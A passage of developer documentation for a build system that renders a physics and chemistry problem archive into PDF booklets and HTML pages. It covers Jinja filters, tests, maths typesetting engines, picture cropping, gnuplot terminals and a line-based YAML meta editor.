`(§ x.apx §)` says `\approx` outright and at `digits:` figures rather than `%g`'s six; `|af`,
`|ag`, `|ae` take an explicit precision and, like `|ef`, consult nothing.

## When the booklet is wrong: `%# HISTORICAL:`

The ancient volumes survive only as their own PDFs, so the booklet is the source -- and
sometimes the booklet is wrong. Where its printed answer does not follow from its own
equations, the source carries a `%# HISTORICAL:` comment on the line it is on, saying what the
booklet prints and what the physics gives. `%` at the start of a line is deleted before the
page, so the note is for whoever reads the source, and `errors/NN.md` repeats it per volume.

Keep the two apart. A **decode loss** -- a square root floated off its line, a minus sign
gone, a fraction flattened into three rows -- is the extraction's fault and is simply repaired.
A **historical error** is the booklet's own, and is marked rather than silently corrected,
because the archive is a record of what was set in 2005 as much as it is a problem set.

Ten are marked so far. **One is still open**: `09/two-weights`, whose own two equations give
l = (V_1 - V_2) rho g/(2k) against the /k it prints.

`02/hilltop-gun` was the other, and recovering volume `02`'s figures closed it -- the drawing
puts v_0 horizontal and measures s horizontally, which is the statement and the printed answer
both, leaving the trajectory equation as the odd one out. A drawing is evidence about the
physics, not only decoration, so an open case in `02`-`11` is worth re-reading once that
volume's figures are in.

## Code layout

Two things `ls` will not tell you: the pint registry, including the `eur`/`€`
currency unit, is set up at module level in `core/builder/jinja.py`, which also
holds the whole filter / global table; and everything in
`core/builder/context/quantities/` is immutable except the symbol.

## What an author may type: `docs/filters.md`

Every filter, global, quantity attribute and `meta.yaml` key, with a worked example of each —
**182 filters and 32 globals** on the Markdown environment alone, of which only 78 names appear
anywhere in `source/`, because until now the only way to find one was to read `jinja.py`.

It is **generated** from the table in `core/builder/reference.py` by
`python -m core.builder.reference`, and `--check` exits nonzero when the file on disk is stale,
which is the CI shape `core/audit/macros.py` already uses. Do not edit it by hand.

The table is what it is — rather than a scrape of the docstrings — because the docstrings are
written for whoever maintains the code (`num`'s explains why it is idempotent) and ten filter
roots have none at all. An author needs "what do I type and what comes out", which is a different
text about the same function.

Three tests hold it to the code, and the point is that **drift fails the suite rather than
shipping**: the table's names must equal the registered names *in both directions*, so a filter
added without an entry goes red; every example is **rendered and compared** with the output
printed beside it; and `docs/filters.md` must match the generator. Adding a filter now means
adding its entry, and the example is executable, so it cannot be wrong for long.

**The two environments are disjoint**, which nothing said before: `MarkdownJinjaRenderer` serves
`.md` (and `.svg`/`.tikz` through `PictureJinjaRenderer`) and `StaticRenderer` serves `.jtex`.
`|disp` is written 5509 times and exists only in the first; `|upnth` is written 11 times and
exists only in the second. Either mistake is found by a failed build and by nothing else.

Counts in this file are **hand-written and go stale**, which is what these four did: 191 macros
against 212, 146 packages against 52, 57 names against 78, 4760 `|disp` against 5509. Count over
**resolved** paths when you refresh one -- `source/` holds 84 symlinks, and reading through them
counted `|disp` 6330 times, 821 of them the same files twice.

The editor serves the same table at `/api/reference` and shows it on hover, so the reference is
where the typing is.

## Tests

`uv run pytest` (config in `pytest.ini`). The suite is the fast way to check
anything in `core/` — it covers quantities, formatting, filters, the Jinja
environments and `MathObject` in detail. New filters or quantity behaviour are
expected to come with tests in the matching `core/tests/test_*.py`.

**`core/tests/` must pass in a checkout with no content repositories, no
`build/` and no `.git`**, and that is a rule, not an observation.

The third clause is the one the container found. `.containerignore` excludes `.git/` -- and
`.github/` with it -- so the image is a tree that was **copied rather than cloned**, and
`pytest -q` runs inside it. `core/tests/test_build_stamp.py` reads `git describe` and
`test_containerfile.py`'s CI check reads `.github/workflows/python-app.yml`; both are right to,
and both are five failures in the image that say nothing about dgs. Each carries a skip now --
`pytestmark` on the first, an `is_file()` guard on the second -- and the way to check before
pushing an image is to build the tree the image sees and run the suite in it:

```
git archive HEAD | tar -x -C /tmp/image && rm -rf /tmp/image/.github
cd /tmp/image && PYTHONPATH=. <repo>/.venv/bin/python3 -m pytest -q
```

That reproduces the failure exactly -- five failed before the skips, 0 after -- and is a second
rather than a container build. Nothing under `source/` is
tracked -- `.gitmodules` says so outright, each module names its own
repositories in `modules/<module>/editor.yaml` under `sources:` -- so cloning
them is optional and a core test that needs one fails for everybody who has not.
`descriptors.load_modules` is the usual way in: it knows a module **only** when
`source/<module>/` is populated, so `page.describe('naboj')` is not a core test
however much it looks like one.

Such a test goes in **`modules/<module>/tests/`**, with
`pytestmark = pytest.mark.skipif(not pathlib.Path('source/<module>').is_dir(), …)`
at the top, and `pythonpath = .` in `pytest.ini` is what lets it `import core`
from there. Give the file a name no other module uses -- `test_naboj_page_layout.py`,
not `test_page_layout.py` -- because there are no `__init__.py` under `modules/`
and pytest refuses two test modules with the same basename.

What core *may* lean on is core's own build artefacts. `build/core/i18n/<lang>.yaml`
is the one that bites: pandoc-crossref reads it for `figureTitle`, so without it
every figure word silently falls back to English and `Obrázok 1:` arrives as
`Figure 1:` -- a failure that reads like a broken regex and is a missing file.
`core/tests/conftest.py`'s session-scoped `i18n_built` builds it from
`core/i18n/*.yaml`, all of it core's own, so a suite run before any build behaves
the same as one run after.

The seam that keeps the rest of `core/html/page.py` testable is `repo_root`, on
both `describe()` and `build()`: core hands it a `tmp_path` holding two stub
descriptors, `translated` and `flat`, one of each shape. The stub symlinks `core`
because `build()` reads `core/html/page.css` relative to the working directory,
as `main()` does for everything -- so a stub root has to stand in for the real one
entirely, which is also what lets the two CLI tests `chdir` into it.

## Pandoc

`core/builder/convertor.py` calls pandoc with `--from markdown+smart --to <fmt>
--pdf-engine xelatex --columns=200 --wrap=preserve --filter pandoc-crossref`.
`--wrap=preserve` plus the wide `--columns` mean the rendered Markdown's line
breaks survive into the TeX, so don't reflow rendered output to "fix" long lines.

## HTML output, and the maths in it

A page is `render/ → build/<…>.html` fragments, assembled by `core/html/page.py` into one
`index.html` with the pictures copied in **beside it, under their own names** -- the `src` the
author wrote keeps working and the directory can be sent to anyone as it stands. The CSS is
inlined for the same reason: nothing is fetched and nothing is one level up.

**The prose is set in Minion Pro**, the booklet's own face, with `Minion 3`, `Crimson Pro`,
`EB Garamond`, `Constantia` and `Georgia` behind it and `sans-serif` as the one fallback. That
is not only cosmetic: the maths is SVG sized in `ex` from the `\fontdimen5` xelatex reported
for Minion Pro, and `ex` resolves against whatever the page is actually set in -- so a formula
is the size it was measured to be only when the prose around it is Minion too. Under Georgia,
whose x-height is much larger, every formula came out proportionally small.

**The page is black on white and does not follow `prefers-color-scheme`.** The maths is SVG
taking `currentColor` and the drawings are black ink on nothing, so a dark page would mean
inverting some of the ink and not the rest; `color-scheme: light` says so to the browser too,
which is what stops a scrollbar or a form control going dark on its own.

**A picture keeps its authored height, and may be wider than the measure.** `{height=30mm}`
reaches LaTeX as `\includegraphics[width=\linewidth, height=30mm, keepaspectratio]` -- *fit
the measure, and be at most 30mm tall*. A web page cannot be told a bare height: on a 4:1
drawing 30mm of height asks for 120mm of a page whose width nobody knows. Said as a **width**
it says both at once.

**What bounds it is the window, not the text column.** The booklet clamps a drawing to
`\linewidth` because a page has an edge; a page that scrolls has not, so a wide drawing is let
past the measure and centred on the window instead.

**And it is set at `SCALE` times its printed size**, `2.0` today:
`width: min(240.0mm, calc(100vw - 2rem)); height: auto` for a drawing the booklet prints
120mm wide. That is an editorial choice and not a conversion -- print and screen agree about
the millimetre, and a figure drawn to sit in a 180mm column still reads small on a screen. The
cap is what keeps it honest: doubling a picture that already fills the window changes nothing,
so the scale only reaches the small ones, which are the ones that wanted it. It lives in one
constant in `page.py`, and the tests multiply by it rather than writing the doubled number.

The stylesheet does the centring, and two details of it are load-bearing. The shift is
`left: 50%` with `translateX(-50%)` and **no auto margins** -- auto margins would centre the
element first and the shift would then push it off-centre. And a `<figure>` takes
`width: max-content`, not `fit-content`, because the latter is capped by the container, which
is the one thing a breakout has to get past; shrink-wrapped, it puts the caption under the
picture rather than across a full-width block.

Converting the one into the other needs the drawing's own proportions, which is why `page.py`
does it, with the file in hand, rather than the convertor: `aspect()` reads an SVG's
`width`/`height` (falling back to its `viewBox`, since `width="100%"` is relative to something
we have not got), a PNG's `IHDR` and a JPEG's first `SOF`. A format it cannot read falls back
to a ceiling, which is at least never *too wide*; guessing a ratio would distort the drawing.

It used to *be* that ceiling for everything -- `max-height: 30mm; height: auto` -- and that is
why every picture came out too small. A ceiling only binds when the picture is **larger** than
asked for, and an SVG's intrinsic size is whatever its producer wrote: `29/chopper` is
432x108pt, so it showed 38mm tall where the booklet prints 60.

**A fragment is an intermediate and lives in `build/`; a page is output and lives in
`output/`.** A fragment is to a page what a `.tex` is to a PDF -- it has no `<head>`, so
nothing typesets its `\(…\)`, and its `<img>` point at files that are not beside it. Fragments
used to be written into `output/` and that is exactly how one came to be opened and reported as
broken maths. Everything under `output/` is now a thing you can open:

    ./dgs-build output/seminar/FKS/42/1/1/01/index.html      one page
    ./dgs-build output/seminar/FKS/42/1/1/pages              every page of a round
    ./dgs-build output/naboj/phys/29/problems/chopper/sk/index.html
    ./dgs-build output/naboj/phys/29/languages/sk/pages      every page of a volume, in one language

**A missing picture is boxed, and does not fail the build.** `page.py` puts a red
`Missing picture: …` where the drawing belongs, collects every one, writes the page, names
them on stderr, and exits 0. `FKS/42/1/1/01` is the live case: its solution names four
drawings and the directory holds two, and before this it took the whole round's pages down
with it.

**This is deliberately not the rule for a missing word.** A word goes wrong in one language
and nowhere else, so nothing but a failed build finds it; a hole in a figure is a red box
visible to anyone who opens the page. `build()` still raises `MissingPictures` -- the source
really is wrong, and a caller that ignores it should not do so silently -- and the command
line is what downgrades it to a warning.

**A gnuplot script may also live in a `blocks:` entry, and one does.** `FKS/42/1/1/03` shares a
preamble between three plots that way, and that preamble carried a `set terminal pdf` -- which
no grep over `source/**/*.gp` can see, because the `.gp` only exists after Jinja has run. It
overrode the build's terminal and gnuplot wrote three PDFs into files named `.svg`, with no
error anywhere; the page showed three blank figures. The SVG rule now checks that what came out
starts with a `<` and fails naming the file if it did not.

**Where a unit's fragments are is the module's to say, and it already says it.**
`modules/naboj/editor.yaml` carries `languages: true`, so a Náboj problem holds a directory per
language and a fragment is `<problem>/<lang>/solution.html`; seminar's descriptor carries no
such key, because **seminar is monolingual** -- one language, not one of several that happens to
be checked out -- and its fragments sit in `<problem>/` directly. `page.py` reads that rather
than looking in both places: a rule of "wherever it is" would make a Náboj problem with a
missing language directory assemble quietly from whatever lay beside it. `lang` is wanted
either way -- it picks the i18n and the babel the maths is set with, which a one-language module
has as much as a six-language one.

**And the graph tells it, rather than letting it go and look.** `_page` passes `--files` (the
section order) and `--nested`, because the graph has already decided both -- it computes the
fragment list it declares as inputs, and it knows which module nests. `page.py` used to load
`modules/<module>/editor.yaml` itself, at run time, to decide them again; that file appeared
**nowhere** in the generated graph, so reordering `targets:` reordered every page's sections
with nothing rebuilt, and flipping `languages:` pointed every page edge at the wrong directory
on whatever rebuilt next. The descriptor is now an implicit input of all 4399 page edges, and
asking it is the fallback for a hand-run `python -m core.html.page`.

The order is the **descriptor's**, not the order the fragments were collected in. Those differ:
the walk emits `TRANSLATED` then `SHARED`, so it has `answer-extra` before `answer` where
`editor.yaml` has them the other way round, and taking the walk's order would have silently
reordered every Náboj page.

**The maths is typeset at build time, and there are two engines.**
`page.py --maths latex|mathjax` chooses; `core/html/__init__.py`'s `ENGINE` is only the default.

**The expansion happens in the convertor, not per engine.** `Convertor.expand_for_the_web`
rewrites siunitx and this repository's own parsed macros into plain TeX on the way in, through
`core/filters/siunitx.py` and `dgsmacros.py`, so a fragment holds ordinary maths and both
engines read the same one: MathJax because it has no siunitx extension and cannot express
`\FDiff`, xelatex because plain maths is what it reads anyway. The fixed-arity half of
`math.tex` stays a MathJax macro, in `tools/editor/static/mathjax-dgs.js`, which is what lets
the editor set a fragment in the browser.

There was briefly a second implementation of this, running `macros.lua` and `siunitx.lua` per
page from `core/html/mathjax.py` so that the fragment stayed engine-neutral. Both were written
within a day of each other on either side of `html-output`, and the merge kept this one; the
Lua pair, their generated tables and `core/html/{macros,siunitx}.py` are gone. `mathjax.shim_html`
survives as an empty seam, because an engine-specific rewriting would still belong there.

### A picture is the booklet's picture

There is no separate web drawing. A TikZ drawing, a hand-drawn SVG and a PDF copied in all reach
the page as `build/%.svg` made from `build/%.pdf` -- the same artefact the booklet prints -- so
they cannot drift from what was printed. (A hand-drawn `.svg` short-circuits that and is copied:
round-tripping it through a PDF would cost two conversions to arrive where it started.)

**The converter is `pdftocairo`, and that is not a detail.** `dvisvgm --pdf` was tried first and
reads the format wrongly in two ways these pictures are made of: it gave a plot that sets
`0.25 w` and `0.5 w` a `stroke-width='4'` frame and curve -- a heavy black box and a fat line
where the booklet has a hairline -- and it smears `29/amusement-speed`'s embedded bitmap into
the corner. Both are right out of `pdftocairo`. `core/tests/test_picture_svg.py` converts a plot
whose widths are known and compares in both directions: no width the PDF never asked for, and a
deliberately thick line still thick, so a conversion cannot pass by flattening everything.

### A drawing is cropped to its ink, and the crop is measured on a raster

`build/%.pdf` from `render/%.svg` is `rsvg-convert` and then **`tools/ninja/crop.py`**, which
replaced `pdfcrop` outright -- nothing invokes `pdfcrop` any more, in either build.

`pdfcrop` asks `gs -sDEVICE=bbox` where the marks are, and that walks the page's *marking
operations*. librsvg cannot express a gradient, an opacity or a Gaussian blur in PDF and writes
each one as a **full-page image behind a soft mask** instead, which that device counts as a mark
across the whole canvas however transparent the mask is. So the two things anyone drawing in
Inkscape reaches for were each unusable in their own way:

- **a gradient was never cropped at all** -- the box came back as the canvas. 211 of phys's 620
  drawings, and 70 of them were carrying more than 2 % of their area as white margin;
  `28/northern-sun` was 46 %, printing at 211x222 pt for a drawing that is 164x154;
- **a blur cost minutes.** `29/sinking` has 86 of them and its `pdfcrop` ran for **224.7 s**
  against rsvg-convert's 0.25; its solution drawing had not finished after 216 s. Volume 29's
  29 drawings now build from cold in **3.0 s**.

The box is measured on a **raster** instead: poppler renders the page once and the ink is the
pixels that are not white, which is the question a drawing's size was always asking. Rendering
is what a blur is cheap in, so the pathological file costs 0.78 s and an ordinary one about
40 ms -- faster than `pdfcrop` was even on the flat drawings it could handle.

Three things worth knowing before changing it:

- **One pixel per point.** `pdfcrop` rounded its box outward to whole points unless asked for
  `--hires`, so a 72 dpi raster is exactly as precise as what it replaced, and the raster's own
  quantisation does the outward rounding for free. Cost grows with the square of the resolution
  and precision does not: 300 dpi costs 10 s on the file this exists for.
- **The page is re-converted from the source, not rewritten.** Editing a `/MediaBox` in place
  needs a PDF library and this repository has none; re-rendering the same SVG onto a smaller
  page is the same drawing at the same scale with a different page box. That is why the tool
  takes the pair -- the `.svg` and the `.pdf` that came out of it.
- **A gradient's edge really is a fraction of a point wider than its path**, because the mask is
  an image and resampling spreads it: 40.32 pt at 300 dpi for a nominal 40. The raster finds
  that; the marks found the whole canvas.

**A gnuplot plot skips the conversion and is drawn twice by gnuplot**, once per terminal. One
step shorter, and it takes the PDF parser out of the chain for the files that provoked the bug
above. What it costs is that **the terminal cannot live in the script any more**, because the
two terminals disagree about two things and one line cannot say both. The build supplies
`@gpterm` -- the terminal *and its font* -- and `gppt`, one point in whatever units that
terminal counts in, and a script that wants its own canvas writes

    set terminal @gpterm size 432*gppt, 108*gppt

A script that wants the default writes nothing at all, which is 24 of the 29. Of the five that
do not, one is scholar's STA and was written this way; three are naboj's and were not -- they
still opened `set terminal pdf size 6, 1.5` when the web path was added, and so did
`FKS/42/1/1/03`'s `blocks:` preamble, which is a sixth script that no `.gp` on disk carries.
All four say `@gpterm` now. (It was 42 scripts and twelve before scholar stopped being split by
year: TA1 carried six copies of every drawing, one per course year.)

> **The fifth is `TA1/homework/03/monte-carlo.gp`, which still opens
> `set terminal pdf size 18cm,11cm font "Minion Pro, 20"`** -- the web defect described below
> and not a print one, so TA1 builds clean today and would fail only on a `.svg` nobody asks
> for. The `@gpterm` rewrite of it exists, on an unpushed branch of that repository, and is the
> one that does *not* build: `@gpterm` already carries the font, so pdfcairo refuses
>
>     set terminal @gpterm size 510.236*gppt, 311.811*gppt font "Minion Pro, 10"
>
> outright -- *Duplicated or contradicting arguments in cairo terminal options*. There were
> nine of those, the `monte-carlo.gp` and `voigt.gp` of each course year, and collapsing the
> year level left one of each: this script, and a `voigt.gp` in `TA1/.attic` that nothing
> builds.
>
> **Which way it should go is a choice, and that is why it is still open.** Deleting the
> trailing `font` makes the `@gpterm` version build, at the 6pt the build supplies rather than
> the 10pt its author asked for on a 510pt canvas -- visibly smaller labels on somebody else's
> drawing. Letting `@gpterm` take a size instead is a change here rather than in the content,
> and it is the only way a script can ask for larger type without re-specifying the face.

**`set terminal pdf` left in a script is not a print defect and is a web one**, which is what
made it survive. Re-issued over a `pdfcairo` that is already current it keeps the font *and* the
`fontscale`, so the printed figure is unchanged -- all six of those plots are pixel-identical
across the conversion, and so is volume 29's whole booklet. On the `svg` terminal it is simply a
different terminal, so gnuplot writes a PDF into a file named `.svg` and the page shows a blank
figure. Hence the sniff below, and hence the rule that the terminal is the build's to supply
even where leaving it in the script appears to cost nothing.

Three things about that, each of which cost a wrong picture to find:

- **`pdfcairo` hides a `fontscale 0.5`**, so its `font "Minion Pro, 12"` sets 6pt on the page.
  The `svg` terminal has no such halving, and its `fontscale` scales the glyphs *without*
  scaling the space the layout reserves for them -- so it cannot be used to match, and setting
  it moved the plot area by 16 %. The build passes `fontscale 1` and the size it means. That is
  a no-op for print, proved rather than assumed: all 42 PDFs are byte-identical across the
  change.
- **The `svg` terminal counts in CSS pixels, 96 to the inch**, where `pdfcairo` counts in points,
  72. Hence `gppt` is 4/3 there and 1/72 here, and the font is 8 against 6. Converting the
  canvas and forgetting the font gives a picture of the right shape a quarter too small.
- **Re-issuing `set terminal` resets the font** on the `svg` terminal but not on `pdfcairo`,
  which is why `@gpterm` carries the font rather than the build setting it separately. And
  because gnuplot expands a macro while parsing the line it is on, the assignment and the use
  have to be on different `-e` options.

The remaining difference from print is the grid: `set grid` uses linetype 0, which `pdfcairo`
draws dotted and the `svg` terminal draws as a `2,4` dash of its own. Forcing it changes the
PDF, so it stays.

The maths keeps dvisvgm, deliberately, and the reason is the next section: its output is inlined
into the page, where `pdftocairo`'s `<symbol id="glyph0-1">` would collide across a hundred
formulas and its explicit `fill:rgb(0%,0%,0%)` would defeat `currentColor`.

### `latex`: the booklet's own maths

Every formula goes to the xelatex that sets the booklet, through `core/templates/mathpage.jtex`,
and the SVG it gives back is set in the booklet's own type: MinionPro, `math.tex` loaded,
chemfig drawn rather than approximated -- `chem/01`'s reaction schemes come out as drawings
with no special case anywhere.

**One qualification, and it is the price of expanding in the convertor.** A fragment reaches
this engine with its siunitx already rewritten, so what xelatex sets is
`3\,\mathrm{m}/\mathrm{s}` and not `\qty{3}{\metre\per\second}`. `core/filters/siunitx.py`
is held to what siunitx itself prints under `core/latex/siunitx.tex`, and `core/tests/test_siunitx.py`
is that comparison, so the two agree today -- but it is our arithmetic on the page, not the
package's, and a `\sisetup` changed in the TeX and not in the Python would show here first.
Were the fragment left unexpanded this engine would need none of that, which is the one thing
the rejected per-engine design bought.

Four things make it practical, and the middle two were each got wrong first:

- **One xelatex run per page.** `standalone`'s `multi=dgsmath` puts each formula on its own page,
  so a hundred formulas cost one compile and one `dvisvgm`, about two seconds. Cached under
  `build/.html-math/` by the hash of the formula, the language, and **the preamble that sets
  it** -- `core/html/preamble.py` reads `core/templates/mathpage.jtex` and everything it
  `\input`s, and hashes the contents.

  That last part was missing and it was the one defect here where a **correct rebuild produced
  wrong output**. `tools/ninja/generate.py` has always declared `math.tex` and its neighbours as
  implicit inputs of every page edge, so editing one rebuilt all fifteen thousand pages -- and
  every one of them was reassembled out of SVGs typeset by the *previous* macros. The key was a
  hand-bumped `VERSION = '3'`, and nobody remembers a constant at the moment they are thinking
  about a macro. Green build, wrong maths, invisible in both directions, because a stale cache
  entry and a fresh one are the same bytes on disk.

  `VERSION` survives for what no file's contents can say -- a change to how *this module* sizes
  or recolours the SVG. The preamble list is **read off the template**, following the Jinja
  include into `standalone-preamble.jtex`, and keyed on the inputs' mtimes rather than cached
  once per process: the editor serves for hours, and somebody editing `math.tex` with it open
  should not have to restart it.
- **The baseline is measured, not guessed.** An image does not know where its baseline sits,
  which is what dropped every inline formula onto a line of its own the first time this was
  tried in a browser. The `dgsmath` environment boxes the formula and `\typeout`s
  `DGSMETRIC <height> <depth> <x-height>`; `height` and `vertical-align` follow from those three
  **in `ex`**, which is also what makes a formula scale with the text around it. dvisvgm's own
  absolute `width` and `height` are stripped for that reason -- left on, they would pin the
  formula at one size while the page's type changed around it.
- **A rule is not a glyph.** A glyph is a filled path with no `fill` of its own, so the root's
  `fill="currentColor"` reaches it. A fraction bar, a `\sqrt` overbar and an `\hline` are
  *stroked* paths dvisvgm gives an explicit `stroke='#000'`, which overrides anything inherited
  -- so a fraction bar would keep its own colour while the digits took the page's. Only the
  default ink is rewritten to `currentColor`; a colour the drawing actually chose is left alone.
- **`--no-fonts`** leaves bare paths, which is what lets the ink be the page's at all. No second
  rendering, no second cache, no font to ship.

**`mathpage.jtex` and `standalone.jtex` share one preamble**, `core/templates/standalone-preamble.jtex`,
which each takes with a Jinja `(@ include @)`. A package added to one and not the other is how
the web and the print maths start to differ, and the difference is exactly the kind nobody
notices until a reader compares them -- so they were 73 identical lines held together by a
comment in each saying *"a package added there belongs here too"*, and a comment cannot fail a
build.

**A Jinja include, not a LaTeX `\input`**, because of one line in it: the i18n table is
`build/core/i18n/(* lang *).tex`, and that tag has to be resolved before TeX sees the file. The
include splices the text in, so the rendered `.tex` is byte-for-byte what it was before the file
existed -- which is also the gate the extraction was checked against. A test now asserts that
neither template has started keeping packages of its own again.

**Unifying them found a divergence that had been live.** The booklet loads `chemmacros`, then
`mhchem`, then `\chemsetup{formula=mhchem}`; the standalone templates loaded `mhchem`,
`chemformula` and `chemmacros` and no `\chemsetup` -- so a chemistry drawing compiled on its own
was set by a different chemistry stack from the same drawing inside a booklet. It had never
failed, because the conflict needs `russian` in the babel list and the standalone templates
carried seven languages where the booklet carries nine. Giving them the booklet's nine turned it
into `Command \ch already defined` at `\begin{document}`, which is the right way to find out.
They load the class's arrangement now, `chemformula` included; no source writes `\ch{}` and 201
write `\ce{}`.

It stayed hidden for a second reason worth knowing: the picture `.tex` edge named only
`standalone.jtex`, so moving the preamble out of that file meant **no drawing was rebuilt** when
it changed. The missing dependency was masking the regression. `core/html/preamble.py`'s
`templates()` is what the edge names now, and the two were found together.

The babel call went the same way, into `core/latex/babel.tex`, and that one found something:
babel takes the **last** option as the document's main language, and it was `english` in
`dgs.cls` and `spanish` in the standalone templates. Invisible only because
`build/core/i18n/<lang>.tex` opens with `\selectlanguage` and every document inputs it within a
few lines. The shared file is `dgs.cls`'s list extracted unchanged, so the booklet is identical
by construction -- verified anyway: volume 29's Slovak booklet is 44 pages before and after with
byte-identical `pdftotext` output. Adding a language means one list, before `english`.

### `mathjax`: selectable text, and what it costs

MathJax under node, in Pagella. It buys text a reader can select and a search engine can index,
and a smaller page; it costs the typeface and a reimplementation of two LaTeX packages:

- **The expansion**, which has already happened by the time a fragment reaches this module:
  `Convertor.expand_for_the_web` did it, before pandoc. Nothing is rewritten here.
- **The escape hatch.** chemfig is TikZ in a lab coat, 84 times in `chem/01` alone, and no web
  implementation of it exists. `mathjax.draw()` sends those to LaTeX through `mathimage.py` and
  inlines the drawing -- inlined rather than an `<img>`, because `page.py` collects the page's
  pictures *before* the maths is typeset, so an `<img>` written at that point would point into
  the build tree and the directory would stop being self-contained.

`mjx-container` is an unknown element to the browser and therefore inline by default, so a
display would run on in the middle of the sentence that introduced it. MathJax writes
`display="true"` on the ones that are blocks and nothing else distinguishes them; the stylesheet
keys off that.

### Raw LaTeX in prose is dropped by the HTML writer

siunitx and mhchem both work outside maths and the sources use that: `\qty{0.900}{\percent}` and
`\ce{NaCl}` are written in running text **550 times** across phys and chem, with no dollars round
them. pandoc reads each as a `RawInline` of format `tex`, the LaTeX writer passes it through, and
**the HTML writer throws it away without a word** -- `chem/01/robinson` asked its reader for
"prikvapkaný jeden ekvivalent ." with the reagent simply gone, and nothing said so.

`core/filters/rawtex.lua` turns those into `Math` nodes, and its rule is **inverted on purpose**:
anything raw becomes maths *unless* it is known to be layout. A macro nobody listed then appears
on the page, possibly set oddly, instead of vanishing -- and a silent drop is the one failure
with no symptom. What is left out is the handful that mean nothing to a browser: `\vspace`,
`\hspace`, `\newpage`, `\noindent` and their neighbours, which are print instructions a page that
reflows has nowhere to put.

It is not about either engine -- both need it, because without it the material is not in the
fragment for either to set -- and it is **not** a duplicate of `expand_for_the_web`, which runs
before pandoc and therefore before any of this. The two divide cleanly: the expansion consumes
what it knows, siunitx and `math.tex`, and whatever it leaves alone is still a `RawInline` for
this filter to rescue. `\ce` is the whole of that remainder in practice, and it is the case
`chem/01/robinson` lost.

### A siunitx macro in prose is an authoring error

The source is Markdown with Jinja in it. **It is not LaTeX**, so a quantity in running text is a
tag or it is maths -- `(§ m §)` from `values:` for a number the statement gives,
`$\qty{30}{\gram}$` for one it does not -- and a bare `\qty{30}{\gram}` between two words is
neither. `25/czechlights` is how it should read: `$\qty{9.73}{\ohm}$` and
`$\qtylist{3.89;2.16;2.16;0.97}{\ampere}$`, both in running text, both inside dollars.

It went unnoticed because **the booklet is fine**: xelatex loads siunitx and sets a prose `\qty`
perfectly, so nothing downstream ever complained. The web is where it shows, and it shows badly,
because `expand_for_the_web` reaches a prose macro before `rawtex.lua` could promote it and
expands it as though it were already maths:

| written in prose | lands on the page |
|---|---|
| `\qty{0.900}{\percent}` | `0{,}900 %` -- the TeX braces showing |
| `\qty{20}{\celsius}` | `20 ` -- the unit gone |
| `\ang{32.53} od` | `32{,}53^`, then `\circ` alone in a math span, and the space before `od` eaten |

Inside `$…$` all three are right, so the fix is per occurrence and mechanical: add the dollars,
or declare the quantity and write the tag. The audit's **`siunitx-in-prose`** finds them, over
`RE_SI_HEAD` so that the v2 spellings `\SI` and `\si` come with it, and it is quiet for the
four shapes that are already correct -- inline maths, a `$$` block, a code span naming the macro,
and a Jinja tag. `\ce` is deliberately not in the set: mhchem in running text is right, and
`rawtex.lua` is what carries it to the page.

**naboj is at zero**, phys and chem both, and the old count here -- *369 across 68 problems* --
was mostly the check reporting on itself. `only_prose` could not see an inline span wrapped
across a source line, nor a display delimiter indented by four, so the maths inside those read
as prose: of phys's 81, **78 were invented** and three were real. Both gaps are closed (see
*The audit cannot see two shapes of maths* in `phys/errors/sweep-2026-11.md`), the three real
ones are `$\unit{\milli\metre\per\hour}$` in `18/bathmobile`, and what is left in the
repository is **1008 outside naboj** -- `scholar/TA1` 872, `seminar/FKS` 131, `scholar/STA` 5.

**A count in this file that comes from a check is only as good as the check's masking**, which
is what that one cost. Closing the two gaps moved eight checks at once: it took 81 findings away
and revealed 118 that had been hidden, `solution-unlabelled` 0 → 61 above all.

## Style checker

`python -m core.mdcheck <files>`. It infers the module from the *path*
(`path.parts[1]`) and the problem id from `path.parts[5]`, so it only works on
paths shaped `<root>/naboj/<comp>/<vol>/problems/<pid>/<lang>/<file>.md`.

Run it on **rendered** output, not source. On source it reports false positives:
`(§ eq.x|disp(',') §)` trips the "comma not followed by whitespace" rule. Labels
and most other rules are still meaningful on source.

Known checker gap: `format_general` emits Python's `e+NN`, and the "spaces around
`+`" rule flags it (`\qty{1.737e+06}{...}`). Not an authoring error — ignore.

## A meta is edited one key at a time, and never round-tripped

The `/audit` grid writes `tags:`, the three `authors:` roles and `difficulty:` straight into
`meta.yaml`, through `POST /api/meta/<module>/<unit>` -- one key per request. It is the editable
half of a view that was already the right one: a row per problem, grouped by volume, with the
tags and the credits beside each other. Everything else about a meta is still edited as text
through `/api/save`, which is where a change to an `eq:` entry belongs.

**`yaml.safe_load` then `yaml.dump` is not available here, and that is the whole design
constraint.** 748 of the 1374 problem metas carry comments and several of them carry the
*argument* for what they say -- why `28/central-lamp` ignores `answer-literal`, which of two
constants a solution quotes, which ball of `pool/klop-klonk` is the heavy one. A dump deletes all
of it, silently, and reflows the rest; ruamel would keep the comments and still normalise quoting
and flow style across the corpus. So `core/metaedit.py` is a **line edit**, and the parse is the
safety net rather than the mechanism: `assign` rewrites one line, then loads the document before
and after and refuses unless the only difference is at the path it was asked about.

**Nothing is serialised; one line is emitted.** Reading is `yaml.safe_load`, the build's own
reader, and there is no dump anywhere -- what writes is a ten-line emitter covering the three
shapes these keys hold: a flow list of strings, an integer, and absent. So the hand-written YAML
in the whole arrangement is `quote()`, which doubles a `'` for a single-quoted scalar and escapes
`\` and `"` for a double-quoted one.

**Which is why the check has two halves, and had only one for a while.** *Nothing else moved* is
what makes the line edit safe; *this key reads back as what was asked for* is what makes the
emitter safe -- and that was the missing one, because `strip` takes the edited path out of both
documents before comparing them, so the one value a call actually wrote was the one value nothing
looked at. A mangled name would have parsed, satisfied the schema as a string, and been reported
as a success. Both halves run on every call now, so the writer is its own round-trip test.

It is not a hypothetical. **PyYAML reads `a\rb` inside a quoted scalar back as `a b`** -- the
document parses, the schema sees a string, and the name is silently not the name; the value check
refuses it, and refuses a control character the same way. 49 shapes of hostile string are pinned
in `core/tests/test_metaedit.py`, in both quote styles and through both the replace and the
insert path.

**The gate is that a no-op is a no-op.** Assign every one of those keys the value it already
holds, over all 1374 metas, and every file must come back byte-identical -- which is the one
measurement that says the line editor finds the right key in every real file rather than in the
ones somebody thought to test. Two things had to follow the file rather than a house style
before that passed: chem writes `["?"]` at four spaces where phys writes `['Kvík']` at two, so
the quote character is read off the value being replaced and falls back to the document's
majority; and the whitespace each side of the value is kept, because an author who lined a
comment up against its neighbours meant to.

It says no rather than guessing, and the refusals are the interesting part:

- **one or two keys deep**, which is every queryable scalar a problem meta has;
- **single-line values only.** A key whose value continues onto the next line -- a block scalar,
  a block sequence -- is refused by name. All 1374 `tags:` and all 1215 `idea:` are single-line
